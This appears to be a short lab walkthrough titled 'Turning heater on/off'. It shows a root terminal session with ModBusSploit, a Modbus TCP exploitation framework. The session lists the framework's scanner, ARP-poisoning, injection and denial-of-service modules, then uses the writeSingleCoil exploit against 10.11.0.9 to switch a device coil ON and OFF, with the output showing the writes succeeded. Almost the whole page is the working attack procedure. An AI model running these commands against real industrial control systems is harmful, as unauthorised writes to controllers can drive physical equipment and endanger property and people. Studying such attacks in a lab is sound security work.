# Turning heater on/off

┌──(root㉿42fe179373f2)-[/repositories/ModBusSploit]
└─# /opt/.venv/bin/python ./start.py 


	    __  ___          ______             _____       __      _ __ 
	   /  |/  /___  ____/ / __ )__  _______/ ___/____  / /___  (_) /_
	  / /|_/ / __ \/ __  / __  / / / / ___/\__ \/ __ \/ / __ \/ / __/
	 / /  / / /_/ / /_/ / /_/ / /_/ (__  )___/ / /_/ / / /_/ / / /_  
	/_/  /_/\____/\__,_/_____/\__,_/____//____/ .___/_/\____/_/\__/  
	                                         /_/                     


	ModBusSploit , Framework for ModBus TCP Industrial Protocol Exploitation

	VERSION:	1.0
	CODER:		Simone Morelli aka C4l1b4n
	GITHUB:		https://github.com/C4l1b4n/ModBusSploit
	RELEASE: 	30/09/2021

console()> show modules

modules/auxiliary/scanner/scanner
modules/auxiliary/scanner/id_fuzzer
modules/auxiliary/sniff/arp_poisoning
modules/exploit/injection/readDiscreteInput
modules/exploit/injection/writeSingleRegister
modules/exploit/injection/readCoil
modules/exploit/injection/writeSingleCoil
modules/exploit/injection/readInputRegister
modules/exploit/injection/readHoldingRegister
modules/exploit/dos/dosWriteRegisters
modules/exploit/dos/dosWriteCoils
console()> use modules/exploit/injection/writeSingleCoil
console(writeSingleCoil)> show options

------------------------------------------------------------
Name                Value               Info                
------------------------------------------------------------
address                                 Target address to be attacked.
port                502                 Target port to be attacked. Default: 502
id                  1                   Slave's id, value between 1 and 256. Default: 1
register                                Register to read, value between 1 and 65535.
value                                   Bit value to be written, can be ON or OFF


console(writeSingleCoil)> set address 10.11.0.9
[+] address set to 10.11.0.9

console(writeSingleCoil)> set register 0
[+] register set to 0

console(writeSingleCoil)> set value ON
[+] value set to ON

console(writeSingleCoil)> set register 1
[+] register set to 1

console(writeSingleCoil)> exploit
[+]WRITTEN VALUE: 255

console(writeSingleCoil)> set value OFF 
[+] value set to OFF

console(writeSingleCoil)> exploit
[+]WRITTEN VALUE: 0
